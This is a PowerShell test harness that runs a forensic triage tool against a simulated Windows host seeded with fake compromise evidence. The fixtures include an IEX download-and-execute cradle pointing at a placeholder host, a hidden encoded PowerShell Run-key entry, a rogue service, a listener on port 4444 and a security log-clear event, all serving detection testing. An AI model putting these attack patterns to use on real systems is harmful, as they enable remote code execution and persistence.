# Runs Remnant.ps1 against a simulated Windows host with planted, harmless evidence.
# Works on any system with PowerShell 7:  pwsh tests/simulate_windows.ps1
param([string] $Work = (Join-Path ([IO.Path]::GetTempPath()) 'remnant-sim'), [int] $CrashAfter = 0)
$ErrorActionPreference = 'Stop'
$env:SystemRoot = 'C:\Windows'; $env:SystemDrive = 'C:'; $env:ProgramData = 'C:\ProgramData'; $env:PUBLIC = 'C:\Users\Public'
. (Join-Path (Split-Path -Parent $PSScriptRoot) 'powershell/Remnant.ps1') -Mode quick -Out (Join-Path $Work 'cases') -Paths (Join-Path $Work 'disk') -Resume:($CrashAfter -eq 0)
$simT = '2026-12-20T0{0}:15:00'
function Test-RAdmin { $true }
function Get-ROsInfo { @{ name = 'Simulated Windows Server 2019'; version = '10.0.17763'; installed = '2024-01-01T00:00:00Z' } }
function Get-RProcesses {
    $d = '2026-12-20T01:00:00Z'
    foreach ($r in @(@(600, 500, 'wininit.exe', 'C:\Windows\System32\wininit.exe', ''), @(700, 600, 'services.exe', 'C:\Windows\System32\services.exe', ''), @(710, 600, 'lsass.exe', 'C:\Windows\System32\lsass.exe', ''),
        @(800, 700, 'svchost.exe', 'C:\Windows\System32\svchost.exe', 'svchost -k netsvcs'), @(900, 700, 'w3wp.exe', 'C:\Windows\System32\inetsrv\w3wp.exe', ''),
        @(910, 900, 'cmd.exe', 'C:\Windows\System32\cmd.exe', 'cmd /c whoami'), @(920, 4, 'svchost.exe', 'C:\ProgramData\svchost.exe', ''), @(930, 700, 'MsMpEng.exe', 'C:\ProgramData\Microsoft\Windows Defender\Platform\1\MsMpEng.exe', ''))) {
        @{ pid = $r[0]; ppid = $r[1]; name = $r[2]; exe = $r[3]; cmd = $r[4]; user = 'SYSTEM'; start = $d } }
}
function Get-RConnections($n) {
    @{ proto = 'tcp'; local = '10.0.0.5'; lport = 50001; remote = '203.0.113.9'; rport = 443; state = 'ESTABLISHED'; pid = 910; process = 'cmd.exe' }
    @{ proto = 'tcp'; local = '10.0.0.5'; lport = 3389; remote = '10.0.0.77'; rport = 51000; state = 'ESTABLISHED'; pid = 800; process = 'svchost.exe' }
    @{ proto = 'tcp'; local = '0.0.0.0'; lport = 4444; remote = '0.0.0.0'; rport = 0; state = 'LISTEN'; pid = 920; process = 'svchost.exe' }
}
function Get-RLocalIps { '10.0.0.5' }
function Get-RSigner($p) { if ($p -match 'Windows Defender|System32') { 'Microsoft Windows' } else { '' } }
function Get-RDnsNames { 'www.example.com', 'time.windows.com' }
function Get-RHostsLines { '127.0.0.1 localhost', '0.0.0.0 update.microsoft.com' }
function Get-RModulePaths($i) { if ($i -eq 800) { 'C:\Windows\Temp\x.dll', 'C:\Windows\System32\ntdll.dll' } }
function Get-RWebLogFiles { }
$script:reg = @{
    'HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run' = @{ SecurityHealth = 'C:\Windows\System32\SecurityHealthSystray.exe'; Updater = 'powershell -w hidden -enc ' + ('A' * 60) }
    'HKEY_LOCAL_MACHINE\Software\Microsoft\Windows NT\CurrentVersion\Winlogon' = @{ Shell = 'explorer.exe'; Userinit = 'C:\Windows\system32\userinit.exe,' }
    'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\WinDefend' = @{ ImagePath = '"C:\ProgramData\Microsoft\Windows Defender\Platform\1\MsMpEng.exe"'; Start = 2 }
    'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\BadSvc' = @{ ImagePath = 'C:\Users\Public\b.exe'; Start = 2 }
    'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\PortProxy\v4tov4\tcp' = @{ '0.0.0.0/8443' = '10.0.0.9/3389' }
}
function Get-RRegValues($k) { $o = [ordered]@{}; if ($script:reg[$k]) { foreach ($n in $script:reg[$k].Keys) { $o[$n] = $script:reg[$k][$n] } }; $o }
function Get-RRegKeys($k) { if ($k -like '*\Services') { 'WinDefend', 'BadSvc' } elseif ($k -eq 'HKEY_USERS') { 'S-1-5-18' } }
function Get-RTaskFiles { Get-ChildItem (Join-Path $Work 'tasks') -File }
function New-Ev($log, $id, $time, $data) {
    $x = ($data.Keys | ForEach-Object { '<Data Name="{0}">{1}</Data>' -f $_, [Security.SecurityElement]::Escape($data[$_]) }) -join ''
    "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><EventID>$id</EventID><TimeCreated SystemTime='$time.1234567Z'/><Channel>$log</Channel><Computer>SIM</Computer></System><EventData>$x</EventData></Event>"
}
function Read-REventXml($q) {
    if ($q.log -eq 'Security' -and 1102 -in $q.ids) { "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><EventID>1102</EventID><TimeCreated SystemTime='$($simT -f 5).1Z'/><Channel>Security</Channel><Computer>SIM</Computer></System><UserData><LogFileCleared xmlns='http://manifests.microsoft.com/win/2004/08/windows/eventlog'><SubjectUserName>eve</SubjectUserName></LogFileCleared></UserData></Event>"
        New-Ev 'Security' 4732 ($simT -f 4) @{ TargetUserName = 'Administratoren'; TargetSid = 'S-1-5-32-544'; MemberSid = 'S-1-5-21-1-2-3-1105'; SubjectUserName = 'eve' } }
    if (4625 -in $q.ids) { 1..40 | ForEach-Object { New-Ev 'Security' 4625 ($simT -f 2) @{ IpAddress = '10.0.0.66'; TargetUserName = 'administrator' } } }
    if (4624 -in $q.ids -and $q.extra -like "*'3'*") { New-Ev 'Security' 4624 ($simT -f 3) @{ IpAddress = '10.0.0.66'; TargetUserName = 'administrator'; TargetDomainName = 'CORP'; LogonType = '3' } }
    if (4648 -in $q.ids) { New-Ev 'Security' 4648 ($simT -f 4) @{ TargetServerName = 'dc01'; TargetUserName = 'adm'; TargetDomainName = 'CORP' } }
    if (7045 -in $q.ids) { New-Ev 'System' 7045 ($simT -f 4) @{ ServiceName = 'PSEXESVC'; ImagePath = '%SystemRoot%\PSEXESVC.exe' } }
    if ($q.log -like '*PowerShell/*') { New-Ev $q.log 4104 ($simT -f 4) @{ ScriptBlockText = 'IEX (New-Object Net.WebClient).DownloadString("http://x/<a>")' }; New-Ev $q.log 4104 ($simT -f 4) @{ ScriptBlockText = 'Get-ChildItem' } }
    if (1149 -in $q.ids) { "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><EventID>1149</EventID><TimeCreated SystemTime='$($simT -f 3).1Z'/><Channel>RCM</Channel><Computer>SIM</Computer></System><UserData><EventXML xmlns='Event_NS'><Param1>adm</Param1><Param2>CORP</Param2><Param3>10.0.0.77</Param3></EventXML></UserData></Event>" }
}
function Get-CimInstance { throw 'not available in simulation' }
if ($CrashAfter) {
    # stop like a killed process: no report, no cleanup, only the last checkpoint survives
    $script:n = 0
    $real = ${function:Find-RNameIoc}
    function Find-RNameIoc($p) { $script:n++; if ($script:n -eq $CrashAfter) { $script:FilePos = @{ index = $script:n - 1; path = $script:last; scanned = $script:n - 1; unread = 0 }; Save-RState; [Diagnostics.Process]::GetCurrentProcess().Kill() }; $script:last = $p; & $real $p }
}
"EXIT $(Invoke-RMain)"
